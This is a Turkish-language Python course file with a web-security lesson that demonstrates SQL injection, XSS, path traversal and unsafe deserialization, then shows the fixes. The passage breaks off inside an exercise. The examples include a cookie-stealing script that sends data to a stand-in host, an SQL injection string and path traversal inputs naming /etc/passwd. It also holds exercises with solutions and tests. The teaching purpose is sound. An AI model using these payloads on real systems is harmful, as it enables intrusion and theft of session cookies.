/* Kesit Python v2 — web-guvenlik */
(function (W) {
'use strict';
const L = W.PY_LESSONS = W.PY_LESSONS || [];
L.push(
{ id: 'web-guvenlik',
  lv: 'ileri',
  mod: 'Web ve API',
  min: 80,
  title: 'Güvenli Python ve web güvenliği',
  sum: 'OWASP Top 10 çerçevesinde SQL enjeksiyonu, XSS, CSRF, yol geçişi, güvensiz serileştirme ve gizli bilgi sızıntısını Python koduyla gösterip kapatırsın; parolayı tuzlu PBKDF2 ile saklar, HMAC ile imzalı token üretir, KVKK için kişisel veriyi maskeler ve anonimleştirirsin.',
  goals: [
    'OWASP Top 10 kategorilerini tanır, bir kod parçasındaki açığı doğru kategoriye yerleştirebilirim.',
    'SQL enjeksiyonunu ve XSS\'i gösterip parametreli sorgu ve HTML kaçışıyla kapatabilirim.',
    'Parolayı pbkdf2_hmac + tuz ile saklar, secrets ve hmac.compare_digest ile güvenli token üretip doğrularım.',
    'Yol geçişi, eval/pickle/yaml.load tehlikelerini ve bağımlılık açıklarını fark edip güvenli alternatifini yazabilirim.',
    'KVKK kapsamındaki kişisel veriyi maskeleme, takma adlandırma ve genelleme ile koruyabilirim.'
  ],
  body: `
<h2>Neden önemli?</h2>
<p>Ilgaz Bank'ın internet şubesinde tek bir parametresiz SQL sorgusu, saldırganın tüm müşteri tablosunu okumasına yeter. Anadolu Market'in yorum alanında kaçırılmamış tek bir HTML çıktısı, başka müşterilerin oturum çerezlerini çalan bir betiğe dönüşebilir. Güvenlik "sonra bakarız" denilecek bir katman değildir; her fonksiyonda verdiğin küçük kararların toplamıdır. Bu derste saldırıyı önce <b>kendi gözünle görecek</b> (sqlite3 ve saf Python ile, tamamen yerel ve zararsız), sonra doğru kalıpla kapatacaksın.</p>
<div class="warn"><b>Etik çizgi</b>Buradaki teknikleri yalnız kendi kodunda, kendi test ortamında ya da yazılı izin aldığın sistemlerde dene. İzinsiz sisteme saldırı denemesi Türkiye'de de suçtur (TCK 243-245).</div>

<h2>OWASP Top 10: haritayı tanı</h2>
<p>OWASP (Open Worldwide Application Security Project), web uygulamalarında en sık ve en zararlı açık kategorilerini düzenli olarak yayımlar. Aşağıdaki tablo <b>OWASP Top 10:2025</b> listesini özetler (Kasım 2026'da owasp.org/Top10/2025 sayfasından okundu; Türkçe adlar bizim çevirimiz). 2021 listesine göre iki yeni başlık var: A03 tedarik zinciri, A06:2021 "Açıklı ve eski bileşenler" başlığını genişletir; A10 ise tümüyle yenidir. SSRF ayrı başlık olmaktan çıkıp A01 içine alındı. Sıralama da değişti: yanlış yapılandırma 5.'den 2.'ye çıktı, enjeksiyon 3.'den 5.'ye indi. Eski bir rapor ya da sınav sorusu 2021 numaralarını kullanıyorsa kodun yanındaki yılı oku.</p>
<div class="tbl-wrap"><table>
<tr><th>Kod</th><th>Kategori</th><th>Python'da tipik örnek</th><th>Temel savunma</th></tr>
<tr><td>A01</td><td>Bozuk erişim kontrolü (SSRF dahil)</td><td><code>/hesap/42</code> adresinde sahiplik kontrolü yok; kullanıcının verdiği URL'ye sunucudan istek</td><td>Her istekte "bu kayıt bu kullanıcının mı?"; hedef izin listesi</td></tr>
<tr><td>A02</td><td>Güvenlik yanlış yapılandırması</td><td>Üretimde <code>DEBUG=True</code></td><td>Güvenli varsayılan, denetim listesi</td></tr>
<tr><td>A03</td><td>Yazılım tedarik zinciri hataları</td><td>Yıllardır güncellenmemiş ya da doğrulanmadan eklenmiş paket</td><td><code>pip-audit</code>, sürüm sabitleme, güvenilir kaynak</td></tr>
<tr><td>A04</td><td>Kriptografik hatalar</td><td>Parolayı MD5 ya da düz metin saklamak</td><td>PBKDF2/bcrypt/argon2, TLS</td></tr>
<tr><td>A05</td><td>Enjeksiyon (SQL, komut, XSS)</td><td>f-string ile SQL, <code>shell=True</code></td><td>Parametre, kaçış, izin listesi</td></tr>
<tr><td>A06</td><td>Güvensiz tasarım</td><td>Sınırsız deneme hakkı olan şifre sıfırlama</td><td>Tehdit modelleme, oran sınırı</td></tr>
<tr><td>A07</td><td>Kimlik doğrulama hataları</td><td>Zayıf parola, tahmin edilebilir token</td><td><code>secrets</code>, MFA, kilitleme</td></tr>
<tr><td>A08</td><td>Yazılım ya da veri bütünlüğü hataları</td><td>Güvenilmeyen veriyi <code>pickle.loads</code></td><td>JSON, imza doğrulama</td></tr>
<tr><td>A09</td><td>Güvenlik günlüğü ve alarm hataları</td><td>Başarısız girişler loglanmıyor ya da kimse uyarı almıyor</td><td>Yapılandırılmış log, alarm</td></tr>
<tr><td>A10</td><td>İstisnai durumların yanlış ele alınması</td><td>Yetki servisi hata verince <code>except: pass</code> ile isteği geçirmek; yığın izini kullanıcıya göstermek</td><td>Hata durumunda reddet (fail closed), dar <code>except</code>, merkezi hata işleme</td></tr>
</table></div>

<h2>SQL enjeksiyonu: görmek ve kapatmak</h2>
<p>Kullanıcı girdisini SQL metnine yapıştırdığında, girdi <b>veri</b> olmaktan çıkıp <b>kod</b> olur. Aşağıda giriş formu taklidi var; parolayı bilmeden içeri giriliyor.</p>
<pre class="py">import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE kullanici (ad TEXT, parola TEXT)")
db.execute("INSERT INTO kullanici VALUES ('ayse', 'Gizli!123')")

def giris_acikli(ad, parola):
    sql = f"SELECT COUNT(*) FROM kullanici WHERE ad = '{ad}' AND parola = '{parola}'"
    print("Çalışan SQL:", sql)
    return db.execute(sql).fetchone()[0] &gt; 0

def giris_guvenli(ad, parola):
    sql = "SELECT COUNT(*) FROM kullanici WHERE ad = ? AND parola = ?"
    return db.execute(sql, (ad, parola)).fetchone()[0] &gt; 0

saldiri = "' OR '1'='1"
print("Açıklı :", giris_acikli("ayse", saldiri))
print("Güvenli:", giris_guvenli("ayse", saldiri))</pre>
<p>Parametreli sorguda (<code>?</code> ya da <code>%s</code>) değer sürücüye SQL metninden <b>ayrı</b> gider; içinde tırnak olsa bile hiçbir zaman kod olarak yorumlanmaz. Parametre yalnız <b>değerler</b> için çalışır; tablo ya da sütun adı (ör. kullanıcının seçtiği sıralama alanı) dinamikse onu bir <b>izin listesiyle</b> (allowlist) doğrularsın. ORM'ler (SQLAlchemy, Django) varsayılan olarak parametre kullanır; <code>text()</code> ya da <code>raw()</code> içinde f-string yazdığın anda bu koruma biter. Aynı ilke işletim sistemi komutları için de geçerlidir: <code>subprocess.run(["ping", host])</code> liste biçiminde güvenlidir, <code>shell=True</code> ile metin vermek komut enjeksiyonuna kapı açar.</p>

<h2>XSS ve HTML kaçışı</h2>
<p>Siteler arası betik çalıştırma (Cross-Site Scripting, XSS), kullanıcı verisinin HTML'e kaçırılmadan basılmasıyla olur. Tarayıcı, yorum alanına yazılmış <code>&lt;script&gt;</code> etiketini sayfanın kodu sanar ve çalıştırır.</p>
<pre class="py">import html
from jinja2 import Environment

yorum = '&lt;script&gt;fetch("https://kotu.example/?c=" + document.cookie)&lt;/script&gt;'
print("Kaçışsız :", "&lt;p&gt;" + yorum + "&lt;/p&gt;")
print("Kaçışlı  :", "&lt;p&gt;" + html.escape(yorum) + "&lt;/p&gt;")

env = Environment(autoescape=True)
sablon = env.from_string("&lt;p&gt;{{ ad }} yorum yaptı: {{ yorum }}&lt;/p&gt;")
print(sablon.render(ad="Ayşe", yorum=yorum))</pre>
<div class="tbl-wrap"><table>
<tr><th>Karakter</th><th>Kaçış</th><th>Neden</th></tr>
<tr><td><code>&lt;</code> <code>&gt;</code></td><td><code>&amp;lt;</code> <code>&amp;gt;</code></td><td>Etiket açılmasın</td></tr>
<tr><td><code>&amp;</code></td><td><code>&amp;amp;</code></td><td>Varlık (entity) karışmasın</td></tr>
<tr><td><code>"</code> <code>'</code></td><td><code>&amp;quot;</code> <code>&amp;#x27;</code></td><td>Öznitelik değerinden taşmasın</td></tr>
</table></div>
<p>Jinja2'de <code>autoescape=True</code> (Flask'ta varsayılan açık), Django şablonlarında otomatik kaçış varsayılandır. Kaçışı <code>|safe</code> ya da <code>Markup()</code> ile kapatmak, "bu veriye güveniyorum" demektir; kullanıcı verisi için asla yapma. Ek savunma katmanı olarak Content-Security-Policy (CSP) başlığı ve çerezlerde <code>HttpOnly</code> kullanılır.</p>

<h2>Parola saklama: özet, tuz, sabit zamanlı karşılaştırma</h2>
<p>Parola <b>asla</b> düz metin ya da şifrelenmiş (geri çözülebilir) saklanmaz; yavaş, tuzlu bir özet (hash) saklanır. Tuz (salt) her kullanıcı için rastgele üretilir; aynı parolaya sahip iki kullanıcının özetleri farklı olur ve önceden hesaplanmış tablolar işe yaramaz. Yinelemeli (iterated) özet, her tahmini saldırgan için pahalı kılar. MD5 ve tek tur SHA-256 parola için uygun değildir, çünkü çok hızlıdır.</p>
<pre class="py">import hashlib, hmac, secrets

TUR = 100_000   # gerçekte sha256 için 600 bin civarı önerilir

def parola_ozetle(parola: str) -&gt; str:
    tuz = secrets.token_bytes(16)
    ozet = hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, TUR)
    return "$".join(["pbkdf2_sha256", str(TUR), tuz.hex(), ozet.hex()])

def parola_dogrula(parola: str, kayit: str) -&gt; bool:
    _, tur, tuz_hex, ozet_hex = kayit.split("$")
    aday = hashlib.pbkdf2_hmac("sha256", parola.encode(), bytes.fromhex(tuz_hex), int(tur))
    return hmac.compare_digest(aday.hex(), ozet_hex)

k1, k2 = parola_ozetle("Anadolu2025!"), parola_ozetle("Anadolu2025!")
print(k1[:40] + "...")
print("Aynı parola, farklı özet:", k1 != k2)
print(parola_dogrula("Anadolu2025!", k1), parola_dogrula("anadolu2025!", k1))</pre>
<p><code>hmac.compare_digest</code> iki değeri <b>sabit zamanda</b> karşılaştırır. Normal <code>==</code> ilk farklı karakterde durur; süre farkını ölçen bir saldırgan doğru öneki karakter karakter tahmin edebilir (zamanlama saldırısı). <code>secrets</code> modülü kriptografik olarak güvenli rastgelelik verir; token, tuz, sıfırlama kodu için <code>random</code> kullanılmaz, çünkü <code>random</code> tahmin edilebilir.</p>
<pre class="code"># Kendi bilgisayarında: pip install argon2-cffi bcrypt
from argon2 import PasswordHasher
ph = PasswordHasher()
kayit = ph.hash("Anadolu2025!")      # tuz ve parametreler kaydın içinde
ph.verify(kayit, "Anadolu2025!")      # yanlışsa VerifyMismatchError

import bcrypt
kayit = bcrypt.hashpw(b"Anadolu2025!", bcrypt.gensalt(rounds=12))
bcrypt.checkpw(b"Anadolu2025!", kayit)</pre>
<p>Yeni projede argon2id ya da bcrypt tercih edilir; Django varsayılan olarak PBKDF2 kullanır ve argon2'ye geçmeyi destekler. Standart kütüphaneyle kalman gerekirse <code>pbkdf2_hmac</code> doğru seçimdir.</p>

<h2>İmzalı token ve JWT</h2>
<p>JWT (JSON Web Token) üç parçadır: <code>başlık.yük.imza</code>; ilk ikisi base64url ile kodlanmış JSON'dur. Yük <b>şifreli değildir</b>, herkes okuyabilir; güvenliği imzadan gelir: sunucu, gizli anahtarla HMAC-SHA256 imzası hesaplar ve gelen token'daki imzayla karşılaştırır. Yükte parola, TC kimlik no gibi gizli veri taşınmaz; <code>exp</code> (son kullanma) alanı mutlaka kontrol edilir.</p>
<pre class="py">import base64, hashlib, hmac, json

def b64(b: bytes) -&gt; str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

ANAHTAR = b"ortam-degiskeninden-gelen-uzun-rastgele-anahtar"
baslik = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
yuk = b64(json.dumps({"sub": "M-101", "rol": "musteri", "exp": 1767225600}).encode())
imza = b64(hmac.new(ANAHTAR, f"{baslik}.{yuk}".encode(), hashlib.sha256).digest())
token = f"{baslik}.{yuk}.{imza}"
print(token[:60] + "...")
# Yük herkes tarafından okunabilir:
print(json.loads(base64.urlsafe_b64decode(yuk + "==")))</pre>
<p>Gerçek projede <code>PyJWT</code> kullan (<code>jwt.encode</code>, <code>jwt.decode(token, anahtar, algorithms=["HS256"])</code>). <code>algorithms</code> listesini her zaman açıkça ver; "alg: none" kabul eden doğrulayıcılar tarihin klasik açıklarındandır.</p>

<h2>CSRF ve girdi doğrulama</h2>
<p>Siteler arası istek sahteciliği (Cross-Site Request Forgery, CSRF), kullanıcı bankada oturum açıkken başka bir sitenin onun tarayıcısına gizlice "havale yap" formu göndertmesidir. Tarayıcı çerezi otomatik eklediği için sunucu isteği meşru sanar. Savunma: durum değiştiren her istek POST/PUT/DELETE olur, formda sunucunun ürettiği ve oturuma bağlı bir <b>CSRF token</b> bulunur, çerezler <code>SameSite=Lax</code> ya da <code>Strict</code> işaretlenir. Django bunu varsayılan yapar, Flask'ta Flask-WTF eklenir. Yalnız Authorization başlığıyla token taşıyan API'ler CSRF'ten büyük ölçüde etkilenmez.</p>
<p>Girdi doğrulamada kural: <b>izin listesi, yasak listesinden iyidir</b>. "Kötü karakterleri temizlemeye" çalışmak yerine neyin geçerli olduğunu tanımla (uzunluk, karakter kümesi, aralık, biçim) ve geri kalan her şeyi reddet. Pydantic dersinde gördüğün şema doğrulaması bunun en temiz yoludur. Doğrulama sunucuda yapılır; tarayıcıdaki doğrulama yalnız kullanıcı deneyimidir.</p>

<h2>Yol geçişi (path traversal)</h2>
<p>"Rapor indir" uç noktası dosya adını kullanıcıdan alıyorsa, <code>../../etc/passwd</code> gibi bir ad kök klasörün dışına çıkar. Doğru savunma: yolu birleştir, <code>resolve()</code> ile gerçek yola çevir ve kök klasörün <b>içinde</b> kaldığını <code>is_relative_to</code> ile kontrol et. Metin olarak <code>startswith</code> kontrolü yetmez: <code>/srv/raporlar_gizli</code>, <code>/srv/raporlar</code> ile başlar.</p>
<pre class="py">from pathlib import Path

KOK = Path("/srv/raporlar").resolve()

def guvenli_yol(ad: str) -&gt; Path:
    yol = (KOK / ad).resolve()
    if not yol.is_relative_to(KOK):
        raise PermissionError(f"izin verilmeyen yol: {ad}")
    return yol

for ad in ["2025/ocak.csv", "../../etc/passwd", "/etc/shadow", "../raporlar_gizli/x.csv"]:
    try:
        print("OK  ", guvenli_yol(ad))   # Windows'ta C:\\srv\\raporlar\\... görünür
    except PermissionError as e:
        print("RED ", e)</pre>

<h2>eval, pickle ve yaml.load: kodu veriyle karıştırma</h2>
<p><code>eval</code>/<code>exec</code> verilen metni kod olarak çalıştırır; kullanıcıdan gelen "formül" ile sunucunda istediği komutu çalıştırabilir. <code>pickle.loads</code> güvenilmeyen veride keyfi kod çalıştırabilir, çünkü pickle nesne kurarken çağrılacak fonksiyonu verinin içinde taşıyabilir. <code>yaml.load</code> da tam yükleyiciyle Python nesnesi kurabilir.</p>
<pre class="py">import ast, json, yaml

print(ast.literal_eval("[1, 2, {'a': 3}]"))          # yalnız sabit değerler
try:
    ast.literal_eval("__import__('os').getcwd()")
except ValueError as e:
    print("literal_eval reddetti:", type(e).__name__)

metin = "sunucu: anadolu\\nport: 8080\\netiketler: [web, api]"
print(yaml.safe_load(metin))
try:
    yaml.safe_load("!!python/object/apply:os.getcwd []")
except yaml.YAMLError as e:
    print("safe_load reddetti:", type(e).__name__)
print(json.loads('{"tutar": 150.5}'))                 # veri alışverişinde JSON</pre>
<div class="tbl-wrap"><table>
<tr><th>Tehlikeli</th><th>Güvenli alternatif</th></tr>
<tr><td><code>eval(girdi)</code></td><td><code>ast.literal_eval</code>, ya da <code>ast</code> ile sınırlı ifade değerlendirici</td></tr>
<tr><td><code>pickle.loads(dis_veri)</code></td><td><code>json</code>; pickle yalnız kendi ürettiğin ve imzaladığın veride</td></tr>
<tr><td><code>yaml.load(metin)</code></td><td><code>yaml.safe_load(metin)</code></td></tr>
<tr><td><code>subprocess.run(metin, shell=True)</code></td><td><code>subprocess.run(["komut", arg])</code></td></tr>
<tr><td><code>random.choice</code> ile token</td><td><code>secrets.token_urlsafe(32)</code></td></tr>
</table></div>

<h2>Bağımlılıklar ve gizli bilgiler</h2>
<pre class="code">pip install pip-audit bandit
pip-audit -r requirements.txt     # bilinen açıkları (CVE) listeler
bandit -r src/                     # kodda eval, shell=True, zayıf hash gibi kalıpları arar
pip install --require-hashes -r requirements.txt   # paket bütünlüğü</pre>
<p>Gizli bilgi (API anahtarı, veritabanı parolası, JWT anahtarı) koda ve git'e girmez: ortam değişkeni ya da bir gizli yönetici (Vault, bulut secret manager) kullanılır; <code>.env</code> dosyası <code>.gitignore</code>'a eklenir. Git geçmişine bir kez giren anahtar silinse bile geçmişte kalır; yapılacak şey anahtarı <b>iptal edip yenisini üretmektir</b>. Loglara parola, token, kart numarası yazılmaz; yazılacaksa maskelenir. Hata mesajları kullanıcıya iç ayrıntı (SQL, yığın izi) göstermez.</p>

<h2>KVKK: kişisel veriyi korumak</h2>
<p>6698 sayılı Kişisel Verilerin Korunması Kanunu (KVKK), kişisel veriyi işleyen her kurumu bağlar. Geliştirici olarak sorumluluğun: <b>veri minimizasyonu</b> (ihtiyacın olmayan alanı toplama), <b>maskeleme</b> (ekranda ve logda <code>123******01</code>), <b>takma adlandırma</b> (pseudonymization: kimliği anahtarlı bir özetle değiştirmek; anahtar olmadan geri dönülemez ama aynı kişi aynı takma adı alır) ve <b>anonimleştirme</b> (kişiyi hiçbir şekilde tanımlanamaz hale getirmek: adı silmek, yaşı aralığa, adresi il düzeyine indirmek). Analiz ve test ortamına üretim verisi bu işlemlerden geçmeden kopyalanmaz.</p>
<pre class="py">import hmac, hashlib

ANAHTAR = b"kvkk-takma-ad-anahtari"

def maskele_tc(tc: str) -&gt; str:
    return tc[:3] + "*" * 6 + tc[-2:]

def maskele_eposta(e: str) -&gt; str:
    ad, alan = e.split("@")
    return ad[0] + "***@" + alan

def takma_ad(tc: str) -&gt; str:
    return "K-" + hmac.new(ANAHTAR, tc.encode(), hashlib.sha256).hexdigest()[:10]

def yas_araligi(yas: int) -&gt; str:
    alt = yas // 10 * 10
    return f"{alt}-{alt + 9}"

kayit = {"ad": "Ayşe Kaya", "tc": "12345678901", "eposta": "ayse.kaya@example.com", "yas": 34, "il": "İzmir"}
print("Maskeli :", maskele_tc(kayit["tc"]), maskele_eposta(kayit["eposta"]))
print("Analiz  :", {"kisi": takma_ad(kayit["tc"]), "yas": yas_araligi(kayit["yas"]), "il": kayit["il"]})
print("Aynı kişi aynı takma ad:", takma_ad("12345678901") == takma_ad("12345678901"))</pre>
<div class="tip"><b>Altın kurallar</b>Güvenme, doğrula (girdi). Kaçır (çıktı). Parametrele (sorgu). Özetle ve tuzla (parola). Gizli tut (anahtar). En az yetki ver (hesap, veritabanı kullanıcısı). Logla ama maskele.</div>
<div class="note"><b>Gerçek işte</b>Bankacılık ve e-ticaret projelerinde kod incelemesinde (code review) güvenlik kontrol listesi kullanılır: SQL'de f-string var mı, şablonda <code>|safe</code> var mı, parola nasıl saklanıyor, endpoint sahiplik kontrolü yapıyor mu, log'a kişisel veri gidiyor mu. CI hattında bandit, pip-audit ve gitleaks gibi araçlar her PR'da çalışır; yüksek önem dereceli bulgu birleştirmeyi durdurur. Sızma testi (penetration test) yılda en az bir kez ve büyük sürümlerden önce yapılır.</div>

<section class="deep"><span class="eyebrow">Uzmanlaş</span>
<h3>Tehdit modelleme</h3>
<p>Kod yazmadan önce sor: varlıklarımız neler (müşteri verisi, para transferi), kim saldırabilir, hangi giriş noktaları var, en kötü senaryo ne? STRIDE (Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege) her bileşen için bir kontrol listesi verir.</p>
<h3>Derinlemesine savunma</h3>
<p>Tek önleme güvenme. Parametreli sorgu + en az yetkili veritabanı kullanıcısı + WAF + izleme. Güvenlik başlıkları (<code>Content-Security-Policy</code>, <code>Strict-Transport-Security</code>, <code>X-Content-Type-Options: nosniff</code>), oturum çerezlerinde <code>Secure; HttpOnly; SameSite</code>, giriş ve şifre sıfırlamada oran sınırlama (rate limiting) ve hesap kilitleme, yetki kontrollerinde "varsayılan reddet".</p>
<h3>Kriptografiyi kendin icat etme</h3>
<p>Kendi şifreleme algoritmanı yazma; <code>cryptography</code> paketinin yüksek seviyeli <code>Fernet</code> API'si gibi denetlenmiş araçları kullan. Bu derste HMAC ile imza yazmamızın amacı mekanizmayı anlamaktır; üretimde PyJWT, itsdangerous gibi olgun kütüphaneler tercih edilir.</p>
</section>
`,
  ex: [
    { t: 'mc',
      stage: 'Isınma',
      q: 'Parametreli sorgunun (<code>execute(sql, (ad,))</code>) SQL enjeksiyonunu önlemesinin asıl nedeni nedir?',
      o: ['Tırnak ve noktalı virgül karakterlerini girdiden siler', 'Değer SQL metninden ayrı gider ve asla kod olarak yorumlanmaz', 'Sorguyu şifreleyerek veritabanı sunucusuna güvenli kanaldan gönderir', 'Yalnız SELECT sorgularında çalışır, diğerlerinde koruma sağlamaz'],
      a: 1,
      why: 'Sürücü SQL\'i önce derler, değeri ayrı bir kanal olarak bağlar; değer içinde ne olursa olsun veri olarak kalır. Hiçbir karakter silinmez, şifreleme yapılmaz ve INSERT/UPDATE için de çalışır.' },
    { t: 'mc',
      stage: 'Isınma',
      q: 'Token karşılaştırırken <code>==</code> yerine <code>hmac.compare_digest</code> kullanmanın nedeni nedir?',
      o: ['Uzun token\'larda == işlecinden daha hızlı çalışır', 'Büyük ve küçük harf farkını yok sayar', 'Süre farkından token\'ın tahmin edilmesini önler', 'Karşılaştırmadan önce iki token\'ı da şifreler'],
      a: 2,
      why: '== ilk farklı karakterde durduğu için süre, eşleşen önek uzunluğuna göre değişir; compare_digest her zaman aynı sürede biter. Hızlı değildir, harf duyarlıdır ve şifreleme yapmaz.' },
    { t: 'mc',
      stage: 'Isınma',
      q: 'Kullanıcının yüklediği bir yapılandırma dosyasını okuyacaksın. Hangisi güvenlidir?',
      o: ['<code>pickle.loads(veri)</code>', '<code>eval(metin)</code>', '<code>yaml.safe_load(metin)</code>', '<code>yaml.load(metin, Loader=yaml.Loader)</code>'],
      a: 2,
      why: 'safe_load yalnız temel YAML türlerini (sözlük, liste, metin, sayı) kurar. pickle ve tam yükleyicili yaml.load veri içinden Python nesnesi ve çağrı kurabilir; eval ise metni doğrudan kod olarak çalıştırır.' },
    { t: 'predict',
      stage: 'Kodu oku',
      q: 'Bu kod ne yazdırır?',
      code: 'import html\nad = \'<b>Ayşe & "Can"</b>\'\nprint(html.escape(ad))\n',
      o: ['&lt;b&gt;Ayşe &amp; &quot;Can&quot;&lt;/b&gt;', '&lt;b&gt;Ayşe & "Can"&lt;/b&gt;', '<b>Ayşe &amp; &quot;Can&quot;</b>', '&lt;b&gt;Ayşe &amp; "Can"&lt;/b&gt;'],
      a: 0,
      why: 'html.escape varsayılan olarak (quote=True) &lt;, &gt;, &amp; karakterlerinin yanında çift ve tek tırnağı da kaçırır. Böylece değer HTML özniteliği içine konsa bile taşamaz.' },
    { t: 'predict',
      stage: 'Kodu oku',
      q: 'Enjeksiyon denemesi: bu kod kaç satır sayar?',
      code: 'import sqlite3\ndb = sqlite3.connect(":memory:")\ndb.execute("CREATE TABLE hesap (no TEXT, sahip TEXT)")\ndb.executemany("INSERT INTO hesap VALUES (?, ?)", [("TR1", "ayse"), ("TR2", "can"), ("TR3", "ece")])\ngirdi = "ayse\' OR \'1\'=\'1"\nacikli = db.execute(f"SELECT COUNT(*) FROM hesap WHERE sahip = \'{girdi}\'").fetchone()[0]\nguvenli = db.execute("SELECT COUNT(*) FROM hesap WHERE sahip = ?", (girdi,)).fetchone()[0]\nprint(acikli, guvenli)\n',
      o: ['1 1', '3 0', '3 3', '1 0'],
      a: 1,
      why: 'f-string\'li sorguda koşul sahip = \'ayse\' OR \'1\'=\'1\' olur; her satır için doğrudur ve 3 hesabın hepsi sayılır. Parametreli sorguda tüm metin tek bir sahip adı olarak aranır; böyle bir ad olmadığı için 0.' },
    { t: 'predict',
      stage: 'Kodu oku',
      q: 'Metin tabanlı yol kontrolü: bu kod ne yazdırır?',
      code: 'kok = "/srv/raporlar"\nfor yol in ["/srv/raporlar/ocak.csv", "/srv/raporlar_gizli/maas.csv"]:\n    print(yol.startswith(kok))\n',
      o: ['True\nFalse', 'True\nTrue', 'False\nFalse', 'False\nTrue'],
      a: 1,
      why: '"/srv/raporlar_gizli/maas.csv" metni "/srv/raporlar" ile başlar; startswith bu yüzden kök dışındaki klasörü de içeride sanır. Doğru kontrol Path.resolve() ve is_relative_to ile klasör sınırlarına bakar.' },
    { t: 'order',
      stage: 'Kodu oku',
      q: '<p>Parolayı tuzlu PBKDF2 ile özetleyip sonra doğrulayan programın satırlarını sırala.</p>',
      lines: ['import hashlib, hmac, secrets', 'tuz = secrets.token_bytes(16)', 'kayit = (tuz, hashlib.pbkdf2_hmac("sha256", b"Anadolu2025!", tuz, 50_000))', 'aday = hashlib.pbkdf2_hmac("sha256", b"Anadolu2025!", kayit[0], 50_000)', 'print(hmac.compare_digest(aday, kayit[1]))'],
      expect: 'True\n',
      hint: 'Önce kayıt anı (tuz + özet), sonra giriş anı (aynı tuzla yeniden özet), en son sabit zamanlı karşılaştırma.',
      why: 'Doğrulama, saklanan tuzla girilen parolayı aynı tur sayısıyla yeniden özetleyip sonuçları compare_digest ile karşılaştırmaktır. Parolanın kendisi hiçbir yerde saklanmaz.' },
    { id: 'web-guvenlik-1',
      t: 'code',
      stage: 'Rehberli',
      diff: 1,
      q: '<p><code>yorum_karti(ad, yorum)</code> fonksiyonunu yaz: <code>&lt;div class="yorum"&gt;&lt;b&gt;AD&lt;/b&gt;&lt;p&gt;YORUM&lt;/p&gt;&lt;/div&gt;</code> biçiminde HTML döndürsün. Ad ve yorum kullanıcıdan geldiği için ikisi de <code>html.escape</code> ile kaçırılmalı; ayrıca yorumdaki satır sonları (<code>\\n</code>) kaçıştan <b>sonra</b> <code>&lt;br&gt;</code>\'e çevrilmeli.</p>',
      guide: ['html modülünü içe aktar.', 'Adı ve yorumu html.escape ile kaçır.', 'Kaçırılmış yorumda "\\n" karakterlerini <code>&lt;br&gt;</code> ile değiştir (sıra önemli: önce kaçış).', 'f-string ile kalıbı doldurup döndür.'],
      example: 'import html\nurun = "Çay & Şeker <indirim>"\nprint(f"<li>{html.escape(urun)}</li>")\n',
      start: 'import html\n\ndef yorum_karti(ad, yorum):\n    # TODO: ad ve yorumu kaçır, yorumdaki satır sonlarını <br> yap\n    return f\'<div class="yorum"><b>{ad}</b><p>{yorum}</p></div>\'\n',
      sol: 'import html\n\ndef yorum_karti(ad, yorum):\n    guvenli_ad = html.escape(ad)\n    guvenli_yorum = html.escape(yorum).replace("\\n", "<br>")\n    return f\'<div class="yorum"><b>{guvenli_ad}</b><p>{guvenli_yorum}</p></div>\'\n',
      tests: 'assert yorum_karti("Ayşe", "Çok iyi") == \'<div class="yorum"><b>Ayşe</b><p>Çok iyi</p></div>\', "zararsız metin aynen basılmalı"\nk = yorum_karti("<script>x()</script>", "a<img src=x onerror=alert(1)>")\nassert "<script>" not in k and "<img" not in k, "kullanıcı verisindeki etiketler kaçırılmalı"\nassert "&lt;script&gt;" in k, "< işareti &lt; olmalı"\nassert yorum_karti("Can", "satır1\\nsatır2").endswith("<p>satır1<br>satır2</p></div>"), "satır sonları <br> olmalı"\nassert "&lt;br&gt;" in yorum_karti("x", "<br>"), "kullanıcının yazdığı <br> etiket olarak değil metin olarak kalmalı: önce kaçış, sonra dönüşüm"\n',
      hints: ['html.escape(metin) &lt;, >, &, ve tırnakları varlıklara çevirir.', 'Önce kaçırırsan senin eklediğin <br> bozulmaz; önce <br> eklersen kaçış onu da bozar.', 'html.escape(yorum).replace("\\n", "<br>")'],
      why: 'Çıktı kaçışı XSS\'in temel savunmasıdır. Güvenli biçimlendirmeyi (br) kaçıştan sonra eklemek, kullanıcının kendi etiketlerini sokmasını engellerken senin eklediğin etiketin çalışmasını sağlar.' },
    { id: 'web-guvenlik-2',
      t: 'code',
      stage: 'Rehberli',
      diff: 2,
      q: '<p>İki fonksiyon yaz:</p><ul><li><code>parola_ozetle(parola, tur=20000)</code>: 16 baytlık rastgele tuz (<code>secrets</code>) üretip PBKDF2-HMAC-SHA256 uygulasın ve <code>"pbkdf2_sha256$TUR$TUZHEX$OZETHEX"</code> metnini döndürsün.</li><li><code>parola_dogrula(parola, kayit)</code>: kaydı ayrıştırıp aynı tuz ve turla yeniden özetlesin, <code>hmac.compare_digest</code> ile karşılaştırıp <code>True/False</code> döndürsün. Bozuk biçimli kayıtta (4 parça değilse ya da algoritma <code>pbkdf2_sha256</code> değilse) <code>False</code> döndürsün.</li></ul>',
      guide: ['secrets.token_bytes(16) ile tuz üret.', 'hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, tur) ile özet al.', 'Kayıt metnini $ ile birleştir: algoritma, tur, tuz.hex(), ozet.hex().', 'Doğrulamada split("$") ile parçala, parça sayısını ve algoritmayı kontrol et.', 'bytes.fromhex ile tuzu geri al, yeniden özetle, compare_digest ile karşılaştır.'],
      example: 'import hashlib\nozet = hashlib.pbkdf2_hmac("sha256", b"deneme", b"tuz12345", 1000)\nprint(len(ozet), ozet.hex()[:16])\nprint("a$b$c".split("$"))\n',
      start: 'import hashlib, hmac, secrets\n\ndef parola_ozetle(parola, tur=20000):\n    # TODO: tuz üret, özetle, kayıt metnini döndür\n    pass\n\ndef parola_dogrula(parola, kayit):\n    # TODO: ayrıştır, yeniden özetle, sabit zamanlı karşılaştır\n    pass\n',
